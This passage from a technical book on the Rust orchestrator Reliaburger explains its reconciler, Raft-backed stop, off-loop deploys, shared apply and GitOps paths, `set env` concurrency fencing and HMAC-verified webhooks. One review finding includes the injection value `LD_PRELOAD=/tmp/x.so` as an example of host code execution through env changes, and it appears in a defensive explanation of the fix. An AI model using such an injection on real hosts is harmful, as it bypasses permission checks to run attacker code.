Rust enum variants can carry data: `Pending` carries nothing, `Applied { fingerprint }` carries a string, a bit like a tagged union in C where the compiler checks the tag for you. The reconciler writes `Pending` *before* it queues the `Deploy` command and upgrades it to `Applied` only on `Complete`. Both states mean "this node owns resources for the app", so a withdrawn assignment in either state needs a confirmed retirement before its entry disappears. A restarted bun now neither double-deploys converged work nor forgets an interrupted deploy.

The release soak found one more way to fall between the two records, and it needed nobody to crash mid-deploy. The harness restarts bun on all three nodes, one after another. While that happens the leader briefly gives up on node 2 and takes its `frontend` replica away, then hands the very same assignment back a few seconds later. In between, node 2 starts retiring the replica. The stop succeeds. Freeing its address doesn't, not yet: that waits until every other node confirms it has stopped routing there, and the other nodes are busy restarting. So the retirement fails with "will retry", the entry stays `Applied`, and on the next tick the assignment is back with an identical fingerprint. Same fingerprint? Skip it. The replica stayed stopped for good, and `frontend` ran two of its three replicas until the harness gave up ten minutes later. The leader wasn't wrong, either: it had placed the replica on a live node, so it had no reason to place it anywhere else. The fix is one rule: a retirement that doesn't finish drops the entry back to `Pending`. That keeps ownership, so the retirement is retried if the assignment stays gone, and it stops claiming convergence, so a returning assignment gets deployed. The agent's rolling path already turns a stopped replica into a fresh running one. `a_placement_returning_after_a_failed_retirement_is_deployed_again` plays the leader's withdraw-and-return against a stand-in agent whose retirement answers "other nodes have not yet confirmed". Before the fix, it saw the same single "will retry" line the soak journal shows, followed by silence.

## Stopping an app is a decision, not a signal

Stopping an app in a cluster used to be a local affair. `POST /v1/stop/{app}/{namespace}` sent the receiving node's agent a `Stop` command, that node killed its local replicas, and the handler returned. Done — except it wasn't.

The app is *desired state* in Raft. The scheduler places it because the council says it should exist. Kill the local containers and leave the desired state alone, and the very next reconcile tick sees an app that's supposed to be running and isn't, and helpfully deploys it again. You can't stop an app by fighting the reconciler; you have to change its mind. And there's a second failure: ask the *leader* to stop an app it holds no replica of, and the old handler returned a 404 — "no such app here" — even though the app plainly existed cluster-wide.

Both symptoms have one cause: stop wasn't going through Raft. Now it does. In cluster mode, `stop` proposes an `AppDelete` request to the council, exactly the way `apply` proposes an `AppSpec`. The desired state clears, the scheduler stops placing the app, and no reconciler resurrects it. The local container stop becomes best-effort cleanup that runs *after* the delete commits — and because a missing local replica is expected on a leader that holds none, it's no longer an error. Followers can't write to Raft (openraft doesn't forward client writes), so a stop received on a follower forwards to the leader's API, the same leader-forwarding dance `apply` already does. A gated three-node test proves the whole loop: deploy an app, stop it through any node, and watch the desired state clear and *stay* clear across several reconcile ticks.

One thing the handler still got wrong was its answer. Once the Raft write committed it replied `200 OK` with `{"status": "stopped"}`, and `relish` printed `stopped web`. But a commit only records a decision. The workers haven't heard about it yet, and one of them might be unreachable for the next hour (an audit reproduced exactly that, #435). Claiming the app had stopped was a guess. HTTP has a status code for this situation: `202 Accepted` means "I've taken your request, and the work happens later". So a clustered stop now answers `202` with `stopping`, a delete answers `202` with `deleting`, and `relish` says `stop requested for web` and points at `relish status`. Every caller that only checks for success (the CLI, the test runner, the soak harness) carries on unchanged, because `202` is a success. The callers that need the instances gone already poll for that. A standalone node keeps `200` with `stopped`, since there the handler waits for the local stop to finish before it answers.

## A slow deploy shouldn't freeze the node

Here's a bug you only notice under load. The Bun agent runs one central task, its command loop. A `select!` block waits on several things at once: incoming commands, a health-check timer that fires every second, snapshot requests from the cluster, and a shutdown signal. Whichever fires first wins; the loop handles it, then goes back to waiting. Simple, and for most commands it's fine, because most commands are fast.

Deploy is not fast. Pulling an image can take tens of seconds. Init containers run to completion before the main container starts. A rolling redeploy waits for each new replica to report healthy before it retires an old one. And all of that used to run *inside* the command loop, because `handle_command` awaited the whole `deploy` call before returning to the `select!`.

Think about what that means. While one app is pulling a 400MB image, the health-check timer is firing into a loop that can't answer it. Another app goes unhealthy and needs a restart? It waits. A `relish status` call? It waits. A second `apply`? It queues behind the first and can't even *start* until the pull finishes. One slow deploy freezes the whole node. On a busy cluster, that's the difference between a deploy and an outage.

The fix is to get the blocking work off the loop. Each deploy now runs on its own spawned task:

```rust
let worker = DeployWorker {
    grill: self.supervisor.grill().clone(),
    ops: DeployOps { tx: self.deploy_ops_tx.clone() },
};
tokio::spawn(async move {
    worker.run_deploy(config, forward_tx).await;
});
```

`tokio::spawn` hands a future to the runtime to run concurrently, the way you'd start a goroutine in Go or a thread in C — except it's cooperative, not pre-emptive, so it only ever yields at an `.await`. The command loop spawns the worker and returns to its `select!` immediately. The image pull now happens on the worker's task, and while it's parked at that `.await`, the loop is free to answer health checks, restarts, status, and further deploys. Two deploys for different apps land at once? Two tasks, both making progress. A second deploy for the same namespace/name is refused before either worker can race the same supervisor rows.

Spawning fixed responsiveness but created another observability problem: the SSE
stream used to be the only place an in-flight deploy existed. Close your terminal
and the evidence vanished. Now the agent registers a `DeployOperation` before it
spawns the worker. The first standalone SSE item is `Accepted { operation_id }`;
the worker advances the shared record through app, job and route-rebuild phases,
including its current target. `GET /v1/deploys/active` reads those records and
`GET /v1/deploys/operations` adds the newest fifty terminal results.

The forwarding task keeps consuming worker events even after the client drops.
`Complete` records `completed`, `Error` records `failed`, and a channel which
closes without either records `unknown`. Why not assume the worker succeeded?
Because absence of evidence is the exact condition diagnostics need to flag.
The operation history is local runtime evidence; the per-app spec history used
by rollback is a different structure, and the library-side `DeployState` model
doesn't magically become the binary's execution path just because both contain
the word “deploy”.

But here's the catch, and it's the whole design problem. The blocking I/O — `grill.create`, `grill.start`, the init and health polls — can move to the worker, because the grill and the port allocator are cheap to clone (both wrap their real state in an `Arc`, so a clone shares it). The *supervisor state machine* cannot. There is exactly one supervisor, it lives on the command loop behind `&mut self`, and it must stay that way: it's the single source of truth for which instances exist and what state each is in. Health checks read it. Crash restarts mutate it. If a deploy task held its own copy, the two would drift, and drift in a state machine is how you get an instance the health checker thinks is running and the supervisor thinks was never born.

So we split the work by who's allowed to touch what. The worker owns the slow grill I/O. Every state transition, every supervisor mutation, every service-map and networking change travels back to the loop as a message:

```rust
enum DeployOp {
    PrepareFreshInstance { /* … */ reply: oneshot::Sender<Result<PreparedInstance, BunError>> },
    ApplyEgressPreStart  { /* … */ reply: oneshot::Sender<Result<(), BunError>> },
    TransitionState      { instance_id: InstanceId, to: ContainerState,
                           reply: oneshot::Sender<Result<(), BunError>> },
    FinishFreshInstance  { /* … */ reply: oneshot::Sender<Result<(), BunError>> },
    // … one variant per authoritative step
}
```

Each variant carries its arguments and a `oneshot::Sender` — a single-use channel the loop replies down. The worker sends an op, awaits the reply, and drives on. The loop drains these ops in a new `select!` arm, right next to the command and health-check arms, and dispatches each to the same `&mut self` method the old serial code called. No logic moved; only *where it runs* changed.

Trace a fresh instance and you can see the two halves take turns:

```rust
// worker (off the loop)                    // loop (owns the supervisor)
let prepared = self.ops
    .prepare_fresh_instance(…).await?;   // → Preparing, build OCI spec, decrypt secrets
self.grill.create(…).await?;             // the image pull — off the loop
self.ops.apply_egress_pre_start(…).await?; // → program egress before anything runs (#86)
// … init containers, polled here …
self.ops.transition_state(…, Starting).await?;
self.grill.start(…).await?;              // start — off the loop
let ip = self.grill.container_ip(…).await;
self.ops.finish_fresh_instance(…, ip).await?; // → HealthWait, register backend, networking
```

The worker sequences the deploy; the loop applies each authoritative step and stays free between them. Because the loop processes deploy ops in the *same* `select!` as health checks, a slow pull on one app never delays a health transition on another — the pull is parked on a task, and the loop is doing other work. That ordering — create, *then* program egress, *then* start — is exactly the pre-start networking sequence from Chapter 3, preserved to the letter: a replacement replica must never run ahead of its egress policy, off-loop or not.

Two tests pin the behaviour down. The first deploys an app whose `create` sleeps for three seconds, then fires a `Status` command and asserts it's answered in well under that — proof the loop kept moving. The second starts two deploys whose creates both sleep, and checks that *both* creates are in flight before either finishes; serially, the second couldn't start until the first returned. Both tests fail against the old inline deploy and pass against the task-per-deploy one, which is exactly what you want a regression test to do.

## One config, two front doors, one path

A Reliaburger config file describes more than apps. It can declare namespaces (with resource budgets), permissions (who can do what), jobs, and image builds — all in the same TOML. Apps, namespaces and permissions have two routes into desired state: manual `relish apply` and the Lettuce GitOps engine. Manual apply additionally executes jobs. GitOps refuses a tree containing any job before it writes desired state; sharing the configuration format does not give Lettuce a job execution path.

Here's the question that keeps you up at night: do those two doors lead to the same room? If `relish apply` writes an app but silently drops the namespace, while GitOps writes the namespace but mangles the app's identity, then "declarative" is a lie. The cluster's state depends on *how* you applied the config, not *what's in it*. That's the worst kind of bug, because it only shows up when someone switches from one door to the other and wonders why their quota vanished.

For a long time, that was exactly the situation. Manual apply proposed an `AppSpec` for each app and dropped everything else on the floor. GitOps had its own translation step, `resource_change_to_request`, which returned `None` for anything that wasn't an app — jobs, namespaces, permissions, all silently skipped. Two code paths, two sets of blind spots, and no reason to think they'd ever agree.

The fix is structural, not a patch. We wrote one function, `config_to_desired_writes`, that turns a parsed `Config` into the ordered list of Raft writes it implies:

```rust
pub fn config_to_desired_writes(config: &Config) -> Vec<RaftRequest> {
    let mut writes = Vec::new();
    for (name, spec) in &config.namespace {
        writes.push(RaftRequest::NamespaceSpec { name: name.clone(), spec: Box::new(spec.clone()) });
    }
    for (name, spec) in &config.permission {
        writes.push(RaftRequest::PermissionSpec { name: name.clone(), spec: Box::new(spec.clone()) });
    }
    for (name, spec) in &config.app {
        let namespace = spec.namespace.clone().unwrap_or_else(|| "default".into());
        writes.push(RaftRequest::AppSpec { app_id: AppId::new(name, &namespace), spec: Box::new(spec.clone()) });
    }
    writes
}
```

`Box<T>` here is Rust's heap pointer — the same idea as a C `malloc`'d struct behind a pointer, but the compiler frees it for you when the `Box` goes out of scope. We box the specs because `RaftRequest` is an enum, and an enum is as big as its largest variant; boxing the big payloads keeps the whole enum small to move around. `Vec<T>` is a growable array, like Go's slice or C++'s `std::vector`.

Now both front doors call this one function. Manual apply loops over its output and writes each request. GitOps, after diffing the repo against the current state, maps each change through the *same* request shapes. There's no second translation that could drift, because there's no second translation. Notice the ordering, too: namespaces first, then permissions, then apps. A namespace's quota has to be committed before an app schedules against it, or the app's first placement races the budget that's meant to constrain it.

How do you *prove* the two doors agree? You write the test that would have caught the old divergence:

```rust
#[tokio::test]
async fn manual_apply_and_gitops_converge_identically() {
    // Apply the every-kind config by hand to one council…
    for request in config_to_desired_writes(&config) {
        manual.write(request).await.unwrap();
    }
    let manual_state = declarative_json(&manual.desired_state().await);
    // …and sync the identical file through GitOps to another.
    // Then assert the declarative desired state is byte-identical.
}
```

The first time we ran it, it failed — and it failed for a *real* reason. Manual apply keyed an app on its declared namespace (`prod/web`), but the GitOps path hardcoded `default` when it built the app's identity. Same config, two different `AppId`s, two different rooms. The shared write function fixed the manual side; the GitOps translation had to learn to read the app's own namespace instead of assuming `default`. That's the whole point of an acceptance test written against the property you care about: it doesn't care *how* the paths differ, only *that* they agree, so it catches drift you didn't think to look for.

## Three more doors to the same path

The agent benchmark (#1679) watched an agent try to fix a slow app by raising one setting, `POOL_SIZE`, from 5 to 12. On Kubernetes that's `kubectl set env deploy/web POOL_SIZE=12`. On Reliaburger it was "write the whole manifest out, edit one line, apply it", and an agent session often can't write files at all. So 0.3.6 added `relish set env` and `relish apply -f -` (#2858). `relish scale` already existed (#2176).

The tempting way to build `set env` is in `relish`: fetch the app's spec, change the map, send the result to `/v1/apply`. It doesn't work, and the reason is a good one. The spec route redacts every env value before it answers (#2400), because env is where secrets live, so the spec `relish` would fetch says `DB_PASSWORD = "[redacted]"`. Send that back and apply refuses it, because `[redacted]` is a placeholder, not a password; with a looser check, it would have replaced the password. It also has a lost-update window as wide as the network: someone else's apply can land between the fetch and the send, and ours would quietly undo it. Apply has no per-app generation or ETag to guard against that; the only generations it checks are the policies' and the leases'.

So the change happens on the leader, the way `relish scale` already did it. `POST /v1/env/{app}/{namespace}` carries the change, not the spec: `{"set": {"POOL_SIZE": "12"}, "unset": ["DEBUG"]}`. The leader reads the spec it holds, secrets still in it as ciphertext, makes the change, and hands a one-app `Config` to `cluster_apply`, the function `/v1/apply` calls. Validation, policies, owners, agent leases, the Raft write and the rolling deploy are all the apply's. There's no second deploy path to drift. The read and the write happen inside one request on the one node that writes, so the window shrinks from a network round trip to the time between the leader's read and its Raft write. It's narrower, not closed.

Scale and env needed the same thirty lines around that: the role check, the token's scope, the `[permission]` block, forwarding a follower's request to the leader, refusing an app another controller owns or GitOps manages, and ending the progress stream if the token is revoked. Copying them would have been the first step towards two paths that disagree, so they live in one generic function:

```rust
pub(super) struct StoredSpecChange<R> {
    pub(super) verb: &'static str,
    pub(super) action: crate::config::PermissionAction,
    pub(super) body_shape: &'static str,
    pub(super) standalone: &'static str,
    pub(super) build: BuildChangedConfig<R>,
}

pub(super) type BuildChangedConfig<R> =
    fn(&DesiredState, &AppId, R) -> Result<Config, (StatusCode, String)>;

pub(super) async fn change_stored_spec<R: serde::de::DeserializeOwned>(
    state: ApiState,
    caller: SpecChangeCaller,
    app: String,
    namespace: String,
    force: bool,
    body: String,
    change: StoredSpecChange<R>,
) -> Response
```

Two bits of Rust are worth a look. `StoredSpecChange<R>` is generic over `R`, the request body's type: `ScaleRequest` for a scale, `EnvRequest` for env. The bound `R: serde::de::DeserializeOwned` says "serde can build an `R` from bytes it doesn't have to keep borrowing", which is what `serde_json::from_str(&body)` needs. The compiler writes one copy of the function per `R` (monomorphisation), so there's no runtime dispatch, much like a C++ template and unlike a Go interface.

`build` is a function pointer, `fn(...) -> ...`, which is C's `Config (*build)(...)` with the types checked. The `type` alias gives it a name, the way a C `typedef` would; clippy asks for one when a type gets this long to read. Scale passes a closure, `|desired, app_id, request: ScaleRequest| scaled_config(desired, app_id, request.replicas, request.current_replicas)`. A closure that captures nothing from its surroundings coerces to a plain `fn` pointer, so the struct doesn't need a second type parameter for it. If a closure did capture something, the compiler would refuse the coercion, and we'd reach for `impl Fn` instead.

The audit record had one choice to make. The layer records every successful `POST /v1/env/...` as `app.env_changed`, and `env_config` adds the details with `audit::annotate`, just as a scale adds its old and new counts. A scale's details are harmless numbers. An env change's values may be a password someone typed on the command line, so the record names only the keys: `env_set = "DB_PASSWORD,POOL_SIZE"`, `env_unset = "DEBUG"`. `relish set env`'s own output and its `-o json` answer do the same. A test sets `DB_PASSWORD=hunter2` and checks that neither the response nor the serialised audit record contains `hunter2`. Encrypted values don't need anything special: the body's `set` map is a `BTreeMap<String, EnvValue>`, and `EnvValue`'s `Deserialize` already reads `ENC[AGE:...]` as ciphertext, so the value goes into the spec the way a manifest's would.

The permission is `deploy`, not `scale`. A scale changes how many instances run the same spec; new env means new instances running a new spec, which is what a `[permission]` block's `deploy` grants. The route's row in `authz::ROUTE_MATRIX` says `App(DEPLOY)`, and the permission tests, which drive one request per row in that table, picked it up with no new test.

`relish apply -f -` was the small one. `ManifestSource` gained a `Stdin` variant, and `-` parses to it. The read is bounded like a download, at 1 MiB, and refuses an empty pipe: an agent that runs `relish apply -f -` with nothing on standard input should hear that, not get an apply of no apps. The reader is generic too:

```rust
async fn read_stdin<R>(input: R, limit: usize) -> Result<String, RelishError>
where
    R: tokio::io::AsyncRead + Unpin,
```

`AsyncRead` is tokio's trait for "something you can read from without blocking a thread". `Unpin` says the reader can be moved in memory while a read is in flight, so the function doesn't have to pin it first; a byte slice and tokio's `Stdin` both qualify. That lets the unit test pass `"[app.web]...".as_bytes()` instead of the real standard input. `take(limit + 1)` reads one byte past the limit, which is how the function tells a manifest of exactly 1 MiB from a bigger one. A suite test runs the real binary twice, once with `-f app.toml` and once with the same text piped into `-f -`, and checks that the two `--dry-run -o json` plans are identical.

The first version had a hole, which the security review found before it merged. "Through the apply's path" turned out to mean "through `cluster_apply`", and `cluster_apply` isn't the whole of the apply. Two checks live in `apply_handler`, in front of it. One is `authorize_workload`: an app that runs on the host (an `exec` or `script` app, a host-path volume, a runtime knob) needs the `host-exec` permission as well as `deploy`. The other refuses the `[redacted]` placeholder as a value. `set env` skipped both. So a deployer allowed to deploy but not to run host code could set `LD_PRELOAD=/tmp/x.so` on a process app, and ProcessGrill hands an app's env to the host process as it is. That's host code execution with one command. And an agent that read `DB_PASSWORD = "[redacted]"` from a spec could send it straight back and replace the real password.

The fix runs both checks on the spec the change produces, in `change_stored_spec`, before `cluster_apply` sees it: the placeholder check for every change, and `authorize_workload` for a change that, like env, decides what code runs (`StoredSpecChange::judge_as_workload`). A scale doesn't, since it runs more of the same thing. The tests that caught nothing the first time were all about what `set env` does; the ones added after the review are about what a caller is allowed to do through it: a deployer without `host-exec` on a process app, the placeholder, an agent token, an app-scoped token, a lease, a policy denial and the event stream. Each one ran red before its fix. The lesson is an old one with a new shape: when you reuse a path, check where its checks actually live. A function that's called "apply" from two places may hold only half of what "apply" means.

A later review of `set env` found the same lesson once more (#2873). `apply_handler` refuses a write to a `relish test` namespace (`rbtest-*`) that doesn't carry the namespace's test lease, with a 409, before anything else. `change_stored_spec` didn't, so a scale or an env change there ran on into `cluster_apply`. The council still refused it when it came to commit, so nothing leaked, but by then the policies had been judged (and may have written `policy.*` audit records), the image had been bound, and with `--break-lease` someone else's agent lease could have been broken, all for a write that was never going to land. The caller saw a 200 and then an error in the event stream. Now `change_stored_spec` makes the same check first, before it even reads the body or forwards to the leader. We didn't let a test lease through `scale` or `set env` instead: `relish test` changes its apps with applies, and accepting a lease would mean copying apply's owner, expiry and namespace checks into a second place, which is the mistake this section is about.

The review also made `--unset` forgiving. Unsetting a key that isn't set used to be a 404, which made a retry after a lost answer fail. Now it succeeds and changes nothing, as `kubectl set env X-` does. And it put numbers on the edges: a key is at most 256 bytes, a value at most 128 KiB (Linux refuses a longer `KEY=VALUE` string at `execve` anyway), a change at most 100 keys, and no NUL anywhere.

Doing the change on the leader narrows the lost-update window; it doesn't close it. The first version stopped there, and a review counted what still got through (#2872). Two `set env` calls for different keys, a second apart, each read the spec before the other wrote it, and each wrote back the whole spec with only its own key changed: one key vanished, with both commands saying "committed". A test that fires six env changes at once kept one key of the six. Worse, an apply that bumped the image could land between a scale's read and its write, and the scale wrote the old image back.

0.4.0 closes it in two layers. The first is a lock: `ApiState::stored_spec_changes`, a `tokio::sync::Mutex<()>`, held from the leader's read of the spec to its Raft write. A `Mutex<()>` guards no data; holding it is the point, like a bare `pthread_mutex_t` around a critical section in C. Two scales or env changes on the leader now take turns, so the second reads the spec the first wrote, and both land. The guard has to outlive `change_stored_spec`, because the write happens later, in the task `cluster_apply` spawns to stream progress. `lock_owned()` makes that possible: called on an `Arc<Mutex<()>>`, it returns an `OwnedMutexGuard`, which holds its own `Arc` instead of borrowing the mutex, so it carries no lifetime and can move into a spawned task (a `tokio::spawn` future must be `'static`, owning everything it uses). The lock is released when the guard is dropped at the end of that task, whether it committed, was refused or hit an error. One lock for every app is coarser than it needs to be, but these changes take milliseconds, and one lock is far easier to get right than a map of them.

The lock only orders writers that take it, and an apply doesn't. Nor does it survive a change of leader. So the second layer is in the Raft entry itself. The leader hashes the app's spec as it read it, with the revision a proposal already uses (chapter 19: a SHA-256 over the stored spec and its stopped flag), and wraps the write in `RaftRequest::RevisionFenced { app_id, revision, change }`. The state machine hashes what it holds; if the two differ, something else changed the app in between, and it answers `RevisionMoved` and writes nothing. That's optimistic concurrency, what Kubernetes does with `resourceVersion`. It's the third fence of its kind, after the policy generation (chapter 18) and the lease generation (chapter 19), and it nests around them: `RevisionFenced` around `LeaseFenced` around `PolicyFenced` around `AppSpec`. Each layer checks one thing. Comparing hashes of stored state keeps apply deterministic, since every replica holds the same spec at the same log index.

We didn't retry a `RevisionMoved` on the server. The spec being written has been judged by the policies, checked for `host-exec` and had its image bound, all against the old read, and rebuilding it would mean running all of that again inside the write loop. The conflict needs an apply landing in a window of milliseconds, so the user gets a clear error instead: `app web changed while this change was being made: another write committed first, and nothing was written; run it again`, with status 409 in the event stream. Running the command again makes the change on the spec as it now is. A leader that loses leadership mid-change answers 503 rather than forwarding the spec it built, which would drop the fence. An apply racing an apply is still last writer wins, as it should be: each declares the whole spec. `relish rollback` also writes a whole spec, from history, and isn't fenced; it means "put this version back", whatever came between.

The fence adds a `RaftRequest` variant and a `CouncilResponse` variant, which an older node can't read; the 0.4.0 train had already bumped `protocol` and `state`, so the note joins that bump in `src/compatibility.rs`. The tests that ran red first send six env changes at once and check every key landed, run a scale and an env change together and check both, and race an apply that changes the image against a scale and check the image survives.

We left one piece for later: a proposal kind, `relish agent propose set-env`, so that an agent token can propose an env change for a person to approve. It lives in the agent commands, which another change was rewriting at the time, and it followed a few days later; chapter 19 tells it ("One setting, proposed").

## Why "applied" must mean "all of it applied"

GitOps has a second failure mode that's subtler and nastier. A sync isn't one write; it's a batch. A single commit might add a namespace, update a permission, and create three apps. What happens if the second write fails?

The old runner applied each change in a loop, logged failures, and then — regardless of what failed — recorded the commit as applied:

```rust
// old: apply each change, then unconditionally advance the commit
for change in &outcome.changes {
    if let Err(e) = council.write(request).await { eprintln!("failed: {e}"); }
}
sync_state.last_applied_commit = Some(commit);   // ← runs even after a failure
```

Read that again, because it's the bug. `last_applied_commit` is how GitOps knows what it's already done. On the next tick, it fetches the repo, sees the commit hasn't changed, and skips — "already applied, nothing to do." So if a write failed but the commit advanced anyway, that failed resource is now *permanently* missing. It won't retry, because as far as the runner knows, it's done. The namespace you committed just quietly doesn't exist, and nothing ever tries again until some *unrelated* future commit happens to touch the repo.

The fix is a rule you can state in one sentence: the commit advances only if every write in the sync succeeds.

```rust
async fn apply_changes(council: &CouncilNode, changes: &[ResourceChange]) -> Result<usize, String> {
    let mut applied = 0;
    for change in changes {
        let Some(request) = change_to_request(change) else { continue };
        match council.write(request).await {
            Ok(CouncilResponse::Refused { .. }) | Err(_) => {
                return Err(change_id(change).to_string());   // stop; don't advance
            }
            Ok(_) => {}
        }
        applied += 1;
    }
    Ok(applied)
}
```

`Result<usize, String>` is Rust's answer to error handling — a value that's *either* an `Ok` carrying the count, *or* an `Err` carrying the id of the change that failed. There's no exception to forget to catch and no error code to ignore; the caller can't get at the count without acknowledging the failure case. The `let Some(x) = … else { continue }` is a *let-else*: bind `x` if the pattern matches, otherwise run the `else` (which must diverge — here, `continue` to the next change). It's the clean way to say "skip the ones that don't map to a write" without nesting.

(Stopping at the first failure turned out to be too strict: one bad app blocked every change behind it. "GitOps owns what it wrote" below shows how `apply_changes` now tries every change and reports each refusal, while keeping the rule that follows.)

The caller advances `last_applied_commit` only on `Ok`. On `Err`, it leaves the commit untouched and moves on; the next tick sees an unapplied commit and re-runs the whole set. That only works because the writes are idempotent — applying a `NamespaceSpec` that's already there is an upsert, a harmless no-op — so re-running a partially-applied sync converges instead of double-counting. Idempotence is what buys you "just retry the whole thing," which is the simplest correct recovery there is.

The test for this drives `apply_changes` against a council that was never made leader, so every write is refused. The function must stop at the first failure and report *which* change failed, and the app must never reach desired state. Run it against the old code and the commit advances over a wholesale failure; run it against the new code and the failure surfaces, the commit holds, and the next tick gets another go.

The first version of this fix only checked the outer `Err`, and a static review (B15) caught what that misses. `council.write` returns `Result<CouncilResponse, CouncilError>`, and `Err` only means Raft didn't commit the entry. An entry can commit and still be *refused*: the state machine applies it in log order, decides it isn't allowed, and answers `Ok(CouncilResponse::Refused { reason })` with desired state untouched. An app in an `rbtest-*` namespace is one, since only a leased test write may create those. That `Ok` counted as applied, and the commit advanced past a change that never happened. The `match` above names the refusal next to the transport error, so both stop the sync. The pattern `A | B` in one arm matches either shape, and `Ok(_)` after it catches every other response. The test drives `apply_changes` on a real leader with an `rbtest-lease/web` app and expects the refusal to come back as that resource's id.

## Validating with the right namespace context

A permission file can refer to `prod` after an earlier apply created that namespace. The CLI only has the new file, so a validation pass that insists on seeing `[namespace.prod]` there rejects a valid request. Adding the declaration to satisfy the CLI can replace the namespace's existing quota. The server had the right `validate_against` method, but its earlier validation pass rejected the request before that method ran.

We now share the field checks and make the available context explicit. `validate_intrinsic` checks names, resource values, workload specifications, permission actions and build destination syntax. It leaves permission/build namespace existence for live admission. `validate_against` passes the union of inline declarations and committed namespaces to the same checks; offline `validate` uses only inline declarations.

The helper takes `Option<&[String]>`. `None` means the caller has no authoritative namespace catalogue yet; `Some` supplies a borrowed slice, so validation reads the catalogue without owning or copying it. The CLI's apply and deploy paths use the intrinsic pass. A cluster API repeats it, forwards the original credential if needed, and the leader performs the context check before any desired-state write. Standalone admission and offline lint still use full validation.

A build-only apply also reaches the leader for validation, although build execution remains the separate build route. The regressions use the actual HTTP client against a leader and a three-council follower: existing references succeed without replacing the stored quota, and ghost references fail without adding a permission or app. They also check both permission and build manifest loading locally.

## The namespace bug that got away

We fixed the identity mismatch on the *write* side and celebrated. Then someone deleted an app from git and watched the wrong one disappear.

Here's what we missed. The diff engine compares the repo against the current state to work out what changed, and to find *removals* it asks "which apps are in Raft but not in git?" The trouble was how it answered. It keyed everything on the bare app name:

```rust
let current_by_name: BTreeMap<String, _> =
    current.apps.iter().map(|(id, spec)| (id.name.clone(), (id, spec))).collect();
```

Drop `id.namespace` on the floor and `prod/web` and `default/web` collapse into one key, `web`. So when git stopped mentioning `prod/web`, the diff couldn't tell which `web` to remove, and a removal aimed at `prod` could take out `default` instead. We'd fixed the door the app *walks in* through and left the door it *leaves* by broken.

The fix is to diff on the whole identity, never the name alone. Git apps get keyed by the same `AppId` the write path builds:

```rust
let git_apps: BTreeMap<AppId, &AppSpec> = git_config
    .app
    .iter()
    .map(|(name, spec)| (app_id_for(name, spec), spec))
    .collect();

for app_id in current.apps.keys() {
    if !git_apps.contains_key(app_id) {
        changes.push(ResourceChange::Remove { resource_id: app_resource_id(app_id) });
    }
}
```

And the `resource_id` a change carries now spells out the full identity — `app.prod/web`, not `app.web` — so by the time the runner turns it into an `AppDelete`, there's no namespace left to guess. `app_resource_id` and `parse_app_resource_id` are exact inverses; encode an `AppId`, parse it back, get the same `AppId`. The test seeds two same-named apps in different namespaces, drops one from git, and checks that exactly the right one is reconciled away while its twin is left alone.

While we were in there, we killed a related zombie. Jobs were being compared against a set that was *always empty*:

```rust
let current_job_names: BTreeSet<&String> = BTreeSet::new();  // never filled
for name in git_config.job.keys() {
    if !current_job_names.contains(name) { /* always true → always "Add" */ }
}
```

Every sync re-declared every job as new. But jobs run to completion; they aren't reconciled desired state, and there's no job map in Raft to compare against. So the applier quietly dropped these phantom "Adds" while the summary counted them anyway — every sync claimed it added jobs it never wrote. The honest fix is to emit nothing for jobs at all. A job that's present in git is dispatched by the one-shot deploy path; one that's absent was never desired state to re-add. Silence is the correct diff.

## A webhook the whole internet can reach

Polling git every thirty seconds works, but it's slow and wasteful. Every git host will happily *tell* you the moment something changes, if you give it a URL to POST to. So Lettuce exposes one: `POST /v1/gitops/webhook`. Push to the repo, GitHub fires the hook, and the sync runs in the second it takes to deliver, not on the next poll.

There's an obvious problem. Every other route on the agent sits behind a bearer token — you prove who you are, or you get a 401. But GitHub has never heard of your bearer token and never will. It authenticates *its* way: an HMAC-SHA256 signature over the request body, in an `X-Hub-Signature-256` header, computed with a secret you configured on both ends. GitLab does its own thing (`X-Gitlab-Token`, the shared secret sent verbatim). Neither will send a Reliaburger token, so a route that demands one is a route no git host can call.

So the webhook has to be *public* — exempt from the bearer-auth middleware — and yet it can't be *open*, because an unauthenticated "make the cluster sync now" button is a denial-of-service lever anyone on the internet can lean on. The resolution is to move the authentication *into the handler*. The router puts the route on the public side of the split, alongside health and the join endpoint:

```rust
let public = Router::new()
    .route("/v1/health", get(health_handler))
    .route("/v1/cluster/join", post(join_handler))
    .route("/v1/gitops/webhook", post(gitops_webhook_handler))  // public, but HMAC-gated
    .with_state(state.clone());
```

and the handler does the checking itself, over the raw bytes of the body, before it nudges anything:

```rust
// After reserving standalone queue capacity, or selecting the cluster leader:
let mut guard = validator.lock().await;
let admission = guard.reserve(
    &body, signature, gitlab_token, delivery_id, &branch,
)?;

// The standalone handler consumes its reserved channel permit. On the
// cluster leader, admission must be replicated before the HTTP 202:
let receipt = signed_body_digest(&body); // the delivery id's hash, for GitLab
let response = council.write(RaftRequest::GitOpsSyncRequested {
    delivery: receipt.into(),
}).await?;
if let CouncilResponse::GitOpsSyncRequested { generation } = response {
    admission.commit();
    let _ = tx.try_send(()); // wakeup only; the committed generation owns the work
    return (StatusCode::ACCEPTED, Json(serde_json::json!({
        "message": "sync admitted", "generation": generation,
    }))).into_response();
}
// Dropping an uncommitted admission restores the replay and rate reservation.

```

Three checks, in order. The signature must verify against the configured secret — `ring::hmac::verify` does this in constant time, so a wrong signature leaks nothing about how close it was. The delivery id must be one we haven't seen, or a replayed POST (the same signed body, captured and re-sent) would trigger a fresh sync every time. And the request must fit under a rate limit, so a flood of valid hooks can't hammer the sync loop. Only when all three pass can the handler admit the delivery. A standalone API consumes its reserved queue slot. A cluster follower forwards the original authenticated request to the leader; the leader commits a trigger generation through Raft before returning 202 and waking its runner.

What happens *before* those checks matters as much, because anyone who can reach the port can send a request that fails them. On a council node the secret lives in Raft, so the handler has to read it first. It used to call `council.desired_state()`, which clones the whole desired state (every app, placement, job array and image manifest) to read one field, and it did that, and unsealed the secret, while holding the validator's lock (#2388). A few hundred junk requests a second turned into a few hundred deep clones, held the state machine's read lock against Raft's applies, and queued real deliveries behind them until they hit the five-second admission budget. Now the handler reads only that field, with `council.read_desired(|state| state.gitops_config.clone())`, before it takes the lock. `read_desired` takes a closure that borrows the state for the length of the call, so the caller copies out what it needs and nothing else. The validator also remembers the `StoredGitOpsConfig` it was last keyed from and unseals only when the stored value changes. A bad signature now costs one small clone and one HMAC. `a_webhook_with_a_bad_signature_never_clones_the_desired_state` and its good-signature twin count whole-state clones through the council's test-only counter and expect none.

